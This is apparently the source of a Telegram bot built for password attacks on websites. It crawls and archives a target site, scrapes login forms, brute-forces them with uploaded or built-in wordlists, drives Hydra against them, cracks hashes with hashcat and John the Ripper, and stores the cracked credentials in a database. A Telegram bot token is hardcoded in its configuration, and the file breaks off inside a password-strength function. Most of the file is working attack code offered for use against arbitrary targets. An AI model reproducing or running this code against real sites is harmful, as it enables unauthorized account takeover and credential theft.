import os
import re
import sys
import json
import time
import base64
import hashlib
import logging
import asyncio
import subprocess
import tempfile
import sqlite3
import zipfile
import shutil
import uuid
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Set
from datetime import datetime
from urllib.parse import urlparse, urljoin, urldefrag
from io import BytesIO

import requests
import aiohttp
from bs4 import BeautifulSoup
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, Document
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# ========================
# CONFIGURATION
# ========================

BOT_TOKEN = "8643516923:AAFhSoGkBQph0LE3w-YaL3KeYWDfzlmXx-w"
ADMIN_IDS = [5250744640]  # Your Telegram user IDs
DB_PATH = "sessions.db"
WORDLIST_DIR = "/usr/share/wordlists"
RESULTS_DIR = "results"
DOWNLOAD_DIR = "website_downloads"

# RockYou path
ROCKYOU_PATH = f"{WORDLIST_DIR}/rockyou.txt"

os.makedirs(RESULTS_DIR, exist_ok=True)
os.makedirs(WORDLIST_DIR, exist_ok=True)
os.makedirs(DOWNLOAD_DIR, exist_ok=True)

# ========================
# LOGGING
# ========================

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO,
    handlers=[
        logging.FileHandler('bot.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# ========================
# DATABASE
# ========================

def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS sessions
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  user_id INTEGER,
                  target TEXT,
                  type TEXT,
                  status TEXT,
                  result TEXT,
                  started_at TIMESTAMP,
                  finished_at TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS cracked_creds
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  target TEXT,
                  username TEXT,
                  password TEXT,
                  type TEXT,
                  found_at TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS upload_wordlists
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  user_id INTEGER,
                  filename TEXT,
                  file_path TEXT,
                  password_count INTEGER,
                  uploaded_at TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS website_downloads
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  user_id INTEGER,
                  url TEXT,
                  zip_path TEXT,
                  file_count INTEGER,
                  size_bytes INTEGER,
                  downloaded_at TIMESTAMP)''')
    conn.commit()
    conn.close()

def save_cracked(target, username, password, crack_type):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT INTO cracked_creds (target, username, password, type, found_at) VALUES (?, ?, ?, ?, datetime('now'))",
              (target, username, password, crack_type))
    conn.commit()
    conn.close()

def save_wordlist_record(user_id, filename, file_path, count):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT INTO upload_wordlists (user_id, filename, file_path, password_count, uploaded_at) VALUES (?, ?, ?, ?, datetime('now'))",
              (user_id, filename, file_path, count))
    conn.commit()
    conn_id = c.lastrowid
    conn.close()
    return conn_id

def save_download_record(user_id, url, zip_path, file_count, size_bytes):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT INTO website_downloads (user_id, url, zip_path, file_count, size_bytes, downloaded_at) VALUES (?, ?, ?, ?, ?, datetime('now'))",
              (user_id, url, zip_path, file_count, size_bytes))
    conn.commit()
    conn_id = c.lastrowid
    conn.close()
    return conn_id

def get_wordlists_for_user(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT id, filename, password_count, uploaded_at FROM upload_wordlists WHERE user_id=? ORDER BY uploaded_at DESC", (user_id,))
    rows = c.fetchall()
    conn.close()
    return rows

def delete_wordlist(wl_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT file_path FROM upload_wordlists WHERE id=?", (wl_id,))
    row = c.fetchone()
    if row and os.path.exists(row[0]):
        os.remove(row[0])
    c.execute("DELETE FROM upload_wordlists WHERE id=?", (wl_id,))
    conn.commit()
    conn.close()

def get_stats():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM cracked_creds")
    total = c.fetchone()[0]
    c.execute("SELECT COUNT(DISTINCT target) FROM cracked_creds")
    targets = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM upload_wordlists")
    wordlists = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM website_downloads")
    downloads = c.fetchone()[0]
    conn.close()
    return total, targets, wordlists, downloads

# ========================
# PASSWORD WORDLISTS
# ========================

EXTENDED_PASSWORD_LIST = [
    # Top 100 most common
    "123456", "password", "12345678", "qwerty", "123456789",
    "12345", "1234", "111111", "1234567", "sunshine",
    "qwerty123", "iloveyou", "princess", "admin", "welcome",
    "666666", "abc123", "football", "123123", "monkey",
    "654321", "!@#$%^&*", "charlie", "aa123456", "donald",
    "password1", "qwerty12345", "1234567890", "letmein", "trustno1",
    "dragon", "baseball", "hockey", "starwars", "master",
    "123123123", "batman", "access", "flower", "passw0rd",
    "shadow", "michael", "superman", "121212", "princess1",
    "999999", "888888", "777777", "555555", "333333",
    # Year-based passwords
    "password123", "password1234", "Password123", "Password@123",
    "Admin123", "admin123", "administrator", "root", "toor",
    # Company/domain related
    "company123", "company@123", "test123", "test@123",
    "demo123", "demo@123", "user123", "user@123",
    # Common variations
    "P@ssw0rd", "p@ssw0rd", "P@$$w0rd", "p@$$w0rd",
    "Passw0rd!", "passw0rd!", "Pass1234", "pass1234",
    "Welcome1", "welcome1", "Welcome123", "welcome123",
    "ChangeMe", "changeme", "Changeme123", "changeme123",
    # Service defaults
    "cisco", "cisco123", "router", "router123",
    "admin1234", "administrator123", "guest", "guest123",
    "temp123", "temporary", "default", "default123",
]

# ========================
# HELPER FUNCTIONS
# ========================

def check_auth(user_id: int) -> bool:
    return user_id in ADMIN_IDS

def sanitize_url(url: str) -> str:
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
    return url

def extract_forms(html: str) -> List[Dict]:
    """Extract login forms from HTML."""
    forms = []
    soup = BeautifulSoup(html, 'html.parser')
    
    for form in soup.find_all('form'):
        form_data = {
            'action': form.get('action', ''),
            'method': form.get('method', 'get').upper(),
            'inputs': []
        }
        
        for input_tag in form.find_all('input'):
            input_type = input_tag.get('type', 'text')
            input_name = input_tag.get('name', '')
            if input_name:
                form_data['inputs'].append({
                    'name': input_name,
                    'type': input_type,
                    'value': input_tag.get('value', '')
                })
        
        if any(inp['type'] == 'password' for inp in form_data['inputs']):
            forms.append(form_data)
    
    return forms

def detect_cms(url: str) -> Optional[str]:
    """Detect CMS/technology stack."""
    try:
        resp = requests.get(url, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
        headers = resp.headers
        html = resp.text.lower()
        
        cms_signatures = {
            'WordPress': ['/wp-content/', '/wp-admin/', 'wp-json', 'wordpress'],
            'Joomla': ['/components/', '/modules/', 'joomla', 'com_content'],
            'Drupal': ['drupal', '/sites/default/', 'Drupal.settings'],
            'Laravel': ['laravel', '_token', 'csrf-token'],
            'Django': ['csrfmiddlewaretoken', 'django', 'sessionid'],
            'ASP.NET': ['__viewstate', '__eventvalidation', 'aspx'],
            'PHP': ['phpsessid', '.php'],
            'Apache': ['Apache'],
            'Nginx': ['nginx'],
            'IIS': ['IIS', 'ASPNET'],
        }
        
        text_to_check = html + str(headers).lower()
        detected = []
        
        for cms, sigs in cms_signatures.items():
            if any(sig.lower() in text_to_check for sig in sigs):
                detected.append(cms)
        
        return ', '.join(detected) if detected else 'Unknown'
    
    except Exception as e:
        logger.error(f"CMS detection failed: {e}")
        return None

# ========================
# WEBSITE SOURCE CODE DOWNLOADER (NEW SYSTEM 1)
# ========================

class WebsiteDownloader:
    """Full website source code downloader - HTML, JS, CSS, all assets."""
    
    ALLOWED_EXTENSIONS = {
        '.html', '.htm', '.xhtml',
        '.js', '.jsx', '.ts', '.tsx', '.vue', '.svelte',
        '.css', '.scss', '.sass', '.less', '.styl',
        '.json', '.xml', '.yml', '.yaml', '.toml',
        '.php', '.asp', '.aspx', '.jsp', '.py', '.rb', '.pl',
        '.svg', '.ico', '.png', '.jpg', '.jpeg', '.gif', '.webp',
        '.woff', '.woff2', '.ttf', '.eot',
        '.map', '.txt', '.md',
        '.config', '.env.example',
    }
    
    MAX_DOWNLOAD_SIZE = 50 * 1024 * 1024  # 50MB per file
    MAX_TOTAL_SIZE = 500 * 1024 * 1024     # 500MB total
    
    def __init__(self, base_url: str, output_dir: str):
        self.base_url = base_url.rstrip('/')
        self.output_dir = output_dir
        self.visited_urls: Set[str] = set()
        self.downloaded_files: List[str] = []
        self.total_size = 0
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
        })
        self.parsed_base = urlparse(self.base_url)
        self.base_domain = self.parsed_base.netloc
        self.base_path = self.parsed_base.path.rstrip('/')
        
        # Create output directory structure
        os.makedirs(output_dir, exist_ok=True)
    
    def _normalize_url(self, url: str) -> Optional[str]:
        """Normalize and validate URL."""
        if not url or url.startswith(('data:', 'javascript:', 'mailto:', 'tel:', '#')):
            return None
        
        # Make absolute
        url = urljoin(self.base_url, url)
        parsed = urlparse(url)
        
        # Remove fragment
        url = urldefrag(url)[0]
        
        # Only download from same domain
        if parsed.netloc and parsed.netloc != self.base_domain:
            return None
        
        # Skip already visited
        if url in self.visited_urls:
            return None
        
        return url
    
    def _get_local_path(self, url: str) -> str:
        """Convert URL to local file path."""
        parsed = urlparse(url)
        path = parsed.path
        
        if not path or path.endswith('/'):
            path += 'index.html'
        
        # Remove query strings for file naming
        if parsed.query:
            safe_query = hashlib.md5(parsed.query.encode()).hexdigest()[:8]
            base, ext = os.path.splitext(path)
            if not ext:
                path = f"{base}_{safe_query}.html"
            else:
                path = f"{base}_{safe_query}{ext}"
        
        # Ensure it has an extension
        if not os.path.splitext(path)[1]:
            path += '.html'
        
        # Build local path
        local_path = self.output_dir + path
        if not local_path.startswith(self.output_dir):
            local_path = os.path.join(self.output_dir, path.lstrip('/'))
        
        return local_path
    
    def _save_file(self, url: str, content: bytes) -> Optional[str]:
        """Save downloaded content to file."""
        local_path = self._get_local_path(url)
        os.makedirs(os.path.dirname(local_path), exist_ok=True)
        
        try:
            with open(local_path, 'wb') as f:
                f.write(content)
            
            self.downloaded_files.append(local_path)
            return local_path
        except Exception as e:
            logger.error(f"Failed to save {local_path}: {e}")
            return None
    
    def _extract_resources(self, html: str, base_url: str) -> List[str]:
        """Extract all resource URLs from HTML."""
        resources = []
        soup = BeautifulSoup(html, 'html.parser')
        
        # CSS files
        for link in soup.find_all('link', rel='stylesheet'):
            href = link.get('href')
            if href:
                resources.append(href)
        
        # JS files
        for script in soup.find_all('script', src=True):
            src = script.get('src')
            if src:
                resources.append(src)
        
        # Images
        for img in soup.find_all('img', src=True):
            src = img.get('src')
            if src:
                resources.append(src)
        
        # Videos, audio
        for tag in soup.find_all(['video', 'audio', 'source'], src=True):
            src = tag.get('src')
            if src:
                resources.append(src)
        
        # iframe sources
        for iframe in soup.find_all('iframe', src=True):
            src = iframe.get('src')
            if src:
                resources.append(src)
        
        # Favicon
        for link in soup.find_all('link', rel=['icon', 'shortcut icon', 'apple-touch-icon']):
            href = link.get('href')
            if href:
                resources.append(href)
        
        # Form actions
        for form in soup.find_all('form', action=True):
            action = form.get('action')
            if action and not action.startswith('#'):
                resources.append(action)
        
        # Anchor hrefs (potential pages)
        for a in soup.find_all('a', href=True):
            href = a.get('href')
            if href and not href.startswith(('#', 'javascript:', 'mailto:', 'tel:')):
                resources.append(href)
        
        return resources
    
    def _download_file(self, url: str) -> Optional[bytes]:
        """Download a single file."""
        try:
            resp = self.session.get(url, timeout=15, stream=True)
            resp.raise_for_status()
            
            # Check content length
            content_length = int(resp.headers.get('Content-Length', 0))
            if content_length > self.MAX_DOWNLOAD_SIZE:
                logger.warning(f"File too large: {url} ({content_length} bytes)")
                return None
            
            content = resp.content
            
            # Check total size
            if self.total_size + len(content) > self.MAX_TOTAL_SIZE:
                logger.warning(f"Total download size exceeded: {self.total_size + len(content)}")
                return None
            
            self.total_size += len(content)
            return content
            
        except Exception as e:
            logger.debug(f"Failed to download {url}: {e}")
            return None
    
    async def download(self) -> Dict:
        """Main download orchestrator."""
        start_time = time.time()
        
        # Start with the base URL
        urls_to_process = [self.base_url]
        
        while urls_to_process and len(self.visited_urls) < 500:  # Max 500 pages
            url = urls_to_process.pop(0)
            
            if url in self.visited_urls:
                continue
            
            self.visited_urls.add(url)
            
            # Download the URL
            content = self._download_file(url)
            if content is None:
                continue
            
            # Save the file
            local_path = self._save_file(url, content)
            if local_path is None:
                continue
            
            # If it's HTML, extract more resources
            if local_path.endswith(('.html', '.htm', '.xhtml', '.php', '.asp', '.aspx')):
                try:
                    html_content = content.decode('utf-8', errors='replace')
                    resources = self._extract_resources(html_content, url)
                    
                    for res_url in resources:
                        normalized = self._normalize_url(res_url)
                        if normalized and normalized not in self.visited_urls:
                            urls_to_process.append(normalized)
                except Exception as e:
                    logger.error(f"Failed to parse HTML from {url}: {e}")
            
            # Small delay to be polite
            await asyncio.sleep(0.1)
        
        elapsed = time.time() - start_time
        
        return {
            'success': True,
            'file_count': len(self.downloaded_files),
            'total_size': self.total_size,
            'pages_visited': len(self.visited_urls),
            'elapsed_seconds': elapsed,
            'output_dir': self.output_dir,
        }
    
    def create_zip(self, zip_path: str) -> str:
        """Create a ZIP archive of all downloaded files."""
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
            for file_path in self.downloaded_files:
                arcname = os.path.relpath(file_path, self.output_dir)
                zf.write(file_path, arcname)
        return zip_path

async def download_website(url: str) -> Dict:
    """Download complete website source code."""
    safe_name = re.sub(r'[^a-zA-Z0-9]', '_', urlparse(url).netloc)
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    output_dir = os.path.join(DOWNLOAD_DIR, f"{safe_name}_{timestamp}")
    zip_path = os.path.join(DOWNLOAD_DIR, f"{safe_name}_{timestamp}.zip")
    
    downloader = WebsiteDownloader(url, output_dir)
    result = await downloader.download()
    
    if result['success'] and result['file_count'] > 0:
        downloader.create_zip(zip_path)
        result['zip_path'] = zip_path
        # Clean up directory, keep zip
        shutil.rmtree(output_dir, ignore_errors=True)
    else:
        result['zip_path'] = None
    
    return result

# ========================
# MULTI-TXT BATCH PASSWORD CRACKER (NEW SYSTEM 2)
# ========================

def read_passwords_from_file(file_path: str) -> List[str]:
    """Read passwords from a text file, one per line."""
    passwords = []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                pwd = line.strip()
                if pwd and not pwd.startswith(('#', '//', ';')):
                    passwords.append(pwd)
        return passwords
    except Exception as e:
        logger.error(f"Failed to read wordlist {file_path}: {e}")
        return []

def merge_wordlists(file_paths: List[str]) -> Tuple[List[str], str]:
    """Merge multiple wordlist files into a unique password list."""
    all_passwords = []
    temp_path = None
    
    for fp in file_paths:
        passwords = read_passwords_from_file(fp)
        all_passwords.extend(passwords)
    
    # Deduplicate while preserving order
    seen = set()
    unique_passwords = []
    for pwd in all_passwords:
        if pwd not in seen:
            seen.add(pwd)
            unique_passwords.append(pwd)
    
    # Write merged file
    if unique_passwords:
        temp_path = os.path.join(RESULTS_DIR, f"merged_{uuid.uuid4().hex[:8]}.txt")
        with open(temp_path, 'w', encoding='utf-8') as f:
            for pwd in unique_passwords:
                f.write(pwd + '\n')
    
    return unique_passwords, temp_path

async def batch_web_bruteforce(url: str, username: str, passwords: List[str], 
                                progress_callback=None) -> Dict:
    """Brute force with unlimited passwords from uploaded files."""
    result = {'success': False, 'password': None, 'attempts': 0, 'output': ''}
    
    try:
        # Get form
        resp = requests.get(url, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
        forms = extract_forms(resp.text)
        
        if not forms:
            result['output'] = "No login forms found"
            return result
        
        form = forms[0]
        action_url = form['action']
        if not action_url.startswith('http'):
            from urllib.parse import urljoin
            action_url = urljoin(url, action_url)
        
        password_field = None
        for inp in form['inputs']:
            if inp['type'] == 'password':
                password_field = inp['name']
                break
        
        if not password_field:
            result['output'] = "No password field found"
            return result
        
        # Also detect username field
        username_field = None
        for inp in form['inputs']:
            if inp['name'].lower() in ['user', 'username', 'email', 'login', 'log', 'mail', 'email_address']:
                username_field = inp['name']
                break
        if not username_field:
            username_field = 'username'
        
        # Test each password
        session = requests.Session()
        total = len(passwords)
        last_progress_report = 0
        
        for i, pwd in enumerate(passwords):
            form_data = {}
            for inp in form['inputs']:
                if inp['type'] == 'password':
                    form_data[inp['name']] = pwd
                elif inp['name'].lower() in ['user', 'username', 'email', 'login', 'log', 'mail', 'email_address']:
                    form_data[inp['name']] = username
                elif inp.get('value'):
                    form_data[inp['name']] = inp['value']
                else:
                    form_data[inp['name']] = ''
            
            try:
                r = session.post(action_url, data=form_data, timeout=8,
                                allow_redirects=True,
                                headers={'User-Agent': 'Mozilla/5.0'})
                
                result['attempts'] += 1
                
                # Check for success indicators
                if r.status_code == 302:
                    result['success'] = True
                    result['password'] = pwd
                    break
                
                text_lower = r.text.lower()
                success_indicators = ['dashboard', 'welcome', 'logout', 'profile', 'my account',
                                      'admin panel', 'control panel', 'settings', 'admin area']
                if any(ind in text_lower for ind in success_indicators):
                    failure_indicators = ['incorrect', 'invalid', 'failed', 'error', 'wrong',
                                          'login failed', 'access denied']
                    if not any(ind in text_lower for ind in failure_indicators):
                        result['success'] = True
                        result['password'] = pwd
                        break
                
                # Progress reporting
                if progress_callback and (i - last_progress_report >= 500 or i == total - 1):
                    last_progress_report = i
                    await progress_callback(i, total, pwd)
                
            except Exception as e:
                logger.error(f"Request failed at attempt {i}: {e}")
                continue
            
            # Rate limiting - small delay every 50 requests
            if i % 50 == 0 and i > 0:
                await asyncio.sleep(0.5)
        
        result['output'] = f"Tested {result['attempts']} out of {total} passwords"
    
    except Exception as e:
        logger.error(f"Batch brute force error: {e}")
        result['output'] = str(e)
    
    return result

async def batch_hashcat_attack(hash_value: str, hash_type: str, passwords: List[str]) -> Dict:
    """Crack hash with provided password list (no file needed)."""
    result = {'success': False, 'password': None, 'output': ''}
    
    # Map hash type to hashcat mode
    hashcat_modes = {
        'md5': 0,
        'sha1': 100,
        'sha256': 1400,
        'sha512': 1700,
        'ntlm': 1000,
        'bcrypt': 3200,
    }
    
    mode = hashcat_modes.get(hash_type, 0)
    
    # Write passwords to temp file
    with tempfile.NamedTemporaryFile(mode='w', suffix='.txt', delete=False, encoding='utf-8') as f:
        for pwd in passwords:
            f.write(pwd + '\n')
        wordlist_path = f.name
    
    # Write hash to temp file
    with tempfile.NamedTemporaryFile(mode='w', suffix='.hash', delete=False) as f:
        f.write(hash_value)
        hash_file = f.name
    
    try:
        cmd = [
            'hashcat', '-m', str(mode),
            hash_file, wordlist_path,
            '--force', '-O', '--potfile-disable',
        ]
        
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        
        try:
            stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=120)
            output = stdout.decode() + stderr.decode()
            result['output'] = output[:2000]
            
            # Check result
            cmd_show = [
                'hashcat', '-m', str(mode),
                hash_file, wordlist_path,
                '--force', '--show'
            ]
            proc2 = await asyncio.create_subprocess_exec(
                *cmd_show,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout2, _ = await proc2.communicate()
            
            if stdout2.strip():
                result['success'] = True
                result['password'] = stdout2.decode().strip().split(':')[-1]
        
        except asyncio.TimeoutError:
            proc.kill()
            result['output'] += "\nHashcat timed out"
    
    finally:
        os.unlink(hash_file)
        os.unlink(wordlist_path)
    
    return result

# ========================
# CORE ATTACK FUNCTIONS
# ========================

async def hydra_attack(target_url: str, username: str, wordlist: str = None) -> Dict:
    """Run Hydra password attack."""
    result = {'success': False, 'password': None, 'output': ''}
    
    from urllib.parse import urlparse
    parsed = urlparse(target_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == 'https' else 80)
    path = parsed.path or '/'
    
    if parsed.scheme == 'https':
        service = f"https-post-form"
    else:
        service = f"http-post-form"
    
    try:
        resp = requests.get(target_url, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
        forms = extract_forms(resp.text)
        
        if forms:
            form = forms[0]
            form_params = []
            password_field = None
            
            for inp in form['inputs']:
                if inp['type'] == 'password':
                    password_field = inp['name']
                    form_params.append(f"{inp['name']}=^PASS^")
                elif inp['type'] == 'submit':
                    form_params.append(f"{inp['name']}={inp['value']}")
                else:
                    val = inp['value'] or '^USER^'
                    if inp['name'].lower() in ['user', 'username', 'email', 'login', 'log']:
                        val = '^USER^'
                    form_params.append(f"{inp['name']}={val}")
            
            if password_field:
                form_string = path + ":" + "&".join(form_params)
                
                failure_strings = ['incorrect', 'invalid', 'failed', 'error', 'wrong',
                                  'not found', 'does not exist', 'try again']
                failure = '|'.join(failure_strings)
                
                hydra_cmd = [
                    'hydra', '-l', username,
                    '-P', wordlist or '/dev/stdin',
                    f'{host}',
                    '-s', str(port),
                    service,
                    form_string + f":{failure}",
                    '-t', '4',
                    '-V',
                    '-I',
                    '-o', f'{RESULTS_DIR}/hydra_{host}.txt'
                ]
                
                logger.info(f"Running Hydra: {' '.join(hydra_cmd)}")
                
                proc = await asyncio.create_subprocess_exec(
                    *hydra_cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE
                )
                
                try:
                    stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=300)
                    output = stdout.decode() + stderr.decode()
                    result['output'] = output
                    
                    if 'password' in output.lower() and 'host' in output.lower():
                        for line in output.split('\n'):
                            if 'password:' in line.lower() and host in line:
                                parts = line.split()
                                for i, p in enumerate(parts):
                                    if p == 'password:':
                                        result['success'] = True
                                        result['password'] = parts[i+1]
                                        break
                
                except asyncio.TimeoutError:
                    proc.kill()
                    result['output'] = "Hydra timed out after 5 minutes"
    
    except Exception as e:
        logger.error(f"Hydra error: {e}")
        result['output'] = str(e)
    
    return result

async def hashcat_attack(hash_value: str, hash_type: str = 'md5') -> Dict:
    """Crack hashes with hashcat."""
    result = {'success': False, 'password': None, 'output': ''}
    
    hashcat_modes = {
        'md5': 0,
        'sha1': 100,
        'sha256': 1400,
        'sha512': 1700,
        'ntlm': 1000,
        'bcrypt': 3200,
    }
    
    mode = hashcat_modes.get(hash_type, 0)
    
    with tempfile.NamedTemporaryFile(mode='w', suffix='.hash', delete=False) as f:
        f.write(hash_value)
        hash_file = f.name
    
    try:
        wordlist = ROCKYOU_PATH if os.path.exists(ROCKYOU_PATH) else None
        
        if wordlist:
            cmd = [
                'hashcat', '-m', str(mode),
                hash_file, wordlist,
                '--force', '-O', '--potfile-disable',
                '--show'
            ]
            
            proc = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, _ = await proc.communicate()
            
            if stdout.strip():
                result['success'] = True
                result['password'] = stdout.decode().strip().split(':')[-1]
                result['output'] = "Found in existing potfile"
            else:
                cmd = [
                    'hashcat', '-m', str(mode),
                    hash_file, wordlist,
                    '--force', '-O', '--potfile-disable',
                    '-r', '/usr/share/hashcat/rules/best64.rule'
                ]
                
                proc = await asyncio.create_subprocess_exec(
                    *cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE
                )
                
                try:
                    stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=60)
                    output = stdout.decode() + stderr.decode()
                    result['output'] = output[:2000]
                    
                    cmd_show = [
                        'hashcat', '-m', str(mode),
                        hash_file, wordlist,
                        '--force', '--show'
                    ]
                    proc2 = await asyncio.create_subprocess_exec(
                        *cmd_show,
                        stdout=asyncio.subprocess.PIPE,
                        stderr=asyncio.subprocess.PIPE
                    )
                    stdout2, _ = await proc2.communicate()
                    
                    if stdout2.strip():
                        result['success'] = True
                        result['password'] = stdout2.decode().strip().split(':')[-1]
                
                except asyncio.TimeoutError:
                    proc.kill()
                    result['output'] += "\nHashcat timed out"
    
    finally:
        os.unlink(hash_file)
    
    return result

async def john_attack(hash_file_path: str) -> Dict:
    """Crack hashes with John the Ripper."""
    result = {'success': False, 'password': None, 'output': ''}
    
    proc = await asyncio.create_subprocess_exec(
        'john', '--wordlist=' + (ROCKYOU_PATH if os.path.exists(ROCKYOU_PATH) else '/dev/stdin'),
        hash_file_path, '--pot=' + RESULTS_DIR + '/john.pot',
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE
    )
    
    try:
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=120)
        result['output'] = stdout.decode()[:2000]
        
        proc2 = await asyncio.create_subprocess_exec(
            'john', '--show', hash_file_path, '--pot=' + RESULTS_DIR + '/john.pot',
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        stdout2, _ = await proc2.communicate()
        output2 = stdout2.decode()
        
        if 'password' in output2.lower() and ':' in output2:
            for line in output2.split('\n'):
                if ':' in line and not line.startswith('['):
                    parts = line.split(':')
                    if len(parts) >= 2:
                        result['success'] = True
                        result['password'] = parts[1]
                        break
    
    except asyncio.TimeoutError:
        proc.kill()
        result['output'] = "John timed out"
    
    return result

async def web_login_bruteforce(url: str, username: str, passwords: List[str]) -> Dict:
    """Direct web form brute force."""
    result = {'success': False, 'password': None, 'attempts': 0}
    
    try:
        resp = requests.get(url, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
        forms = extract_forms(resp.text)
        
        if not forms:
            result['output'] = "No login forms found"
            return result
        
        form = forms[0]
        action_url = form['action']
        if not action_url.startswith('http'):
            from urllib.parse import urljoin
            action_url = urljoin(url, action_url)
        
        password_field = None
        for inp in form['inputs']:
            if inp['type'] == 'password':
                password_field = inp['name']
                break
        
        if not password_field:
            result['output'] = "No password field found"
            return result
        
        session = requests.Session()
        for i, pwd in enumerate(passwords):
            form_data = {}
            for inp in form['inputs']:
                if inp['type'] == 'password':
                    form_data[inp['name']] = pwd
                elif inp['name'].lower() in ['user', 'username', 'email', 'login', 'log']:
                    form_data[inp['name']] = username
                elif inp.get('value'):
                    form_data[inp['name']] = inp['value']
                else:
                    form_data[inp['name']] = ''
            
            try:
                r = session.post(action_url, data=form_data, timeout=5,
                                allow_redirects=True,
                                headers={'User-Agent': 'Mozilla/5.0'})
                
                result['attempts'] += 1
                
                if r.status_code == 302:
                    result['success'] = True
                    result['password'] = pwd
                    break
                
                text_lower = r.text.lower()
                success_indicators = ['dashboard', 'welcome', 'logout', 'profile', 'my account']
                if any(ind in text_lower for ind in success_indicators):
                    failure_indicators = ['incorrect', 'invalid', 'failed', 'error', 'wrong']
                    if not any(ind in text_lower for ind in failure_indicators):
                        result['success'] = True
                        result['password'] = pwd
                        break
            
            except Exception as e:
                logger.error(f"Request failed: {e}")
                continue
        
        result['output'] = f"Tested {result['attempts']} passwords"
    
    except Exception as e:
        logger.error(f"Web brute force error: {e}")
        result['output'] = str(e)
    
    return result

# ========================
# PASSWORD STRENGTH CHECKER
# ========================

def check_password_strength_advanced(password: str) -> str:
    """Analyze password strength in detail."""
    score = 0
    feedback = []
    
    # Length checks
    length = len(password)
    if length >= 8: score += 1
    if length >= 12: score += 1
    if length >= 16: score += 1
    if length >= 20: score += 1
    
    feedback.append(f"📏 Length: {length} chars")
    
    # Character diversity
    has_upper = bool(re.search(r'[A-Z]', password))
    has_lower = bool(re.search(r'[a-z]', password))
    has_digit = bool(re.search(r'[0-9]', password))
    has_special = bool(re.search(r'[!@#$%^&*()_+\-=\[\]{};\':"\\|,.<>\/?~`]', password))
    
    diversity_count = sum([has_upper, has_lower, has_digit, has_special])
    score += diversity_count
    
    if has_upper: feedback.append("🔠 Uppercase: ✅")
    else: feedback.append("🔠 Uppercase: ❌")
    if has_lower: feedback.append("🔡 Lowercase: ✅")
    else: feedback.append("🔡 Lowercase: ❌")
    if has_digit: feedback.append("🔢 Digits: ✅")
    else: feedback.append("🔢 Digits: ❌")
    if has_special: feedback.append("🔣 Special: ✅")
    else: feedback.append("🔣 Special: ❌")
    
    # Common password check
    if password.lower() in [p.lower() for p in EXTENDED_PASSWORD_LIST]:
        score -= 3
        feedback.append("⚠️ Password is in top 100 common passwords!")
    
    # Pattern checks
    if re.search(r'(.)\1{2,}', password):
        score -= 1
        feedback.append("⚠️ Contains repeated characters (e.g., 'aaa')")
    
    if re.search(r'(123|abc|qwerty|zxcvb|asdfg)', password.lower()):
        score -= 1
        feedback.append("⚠️ Contains common sequence (123, abc, qwerty)")
    
    if password.lower() in ['password', 'password123', 'admin', 'letmein', 'welcome']:
        score -= 2
        feedback.append("🚫 This is one of the most common passwords!")
    
    # Entropy estimation (simple)
    char_set_size = 0
    if has_lower: char_set_size += 26
    if has_upper: char_set_size += 26
    if has_digit: char_set_size += 10
    if has_special: char_set_size += 32
    if char_set_size == 0: char_set_size = 1
    
    entropy = length * (char_set_size.bit_length())
    
    feedback.append(f"📊 Estimated entropy: ~{entropy} bits")
    
    # Rating
    if score <= 2:
        rating = "❌ VERY WEAK"
        color = "🔴"
    elif score <= 4:
        rating = "⚠️ WEAK"
        color = "🟠"
    elif score <= 6:
        rating = "🟡 MODERATE"
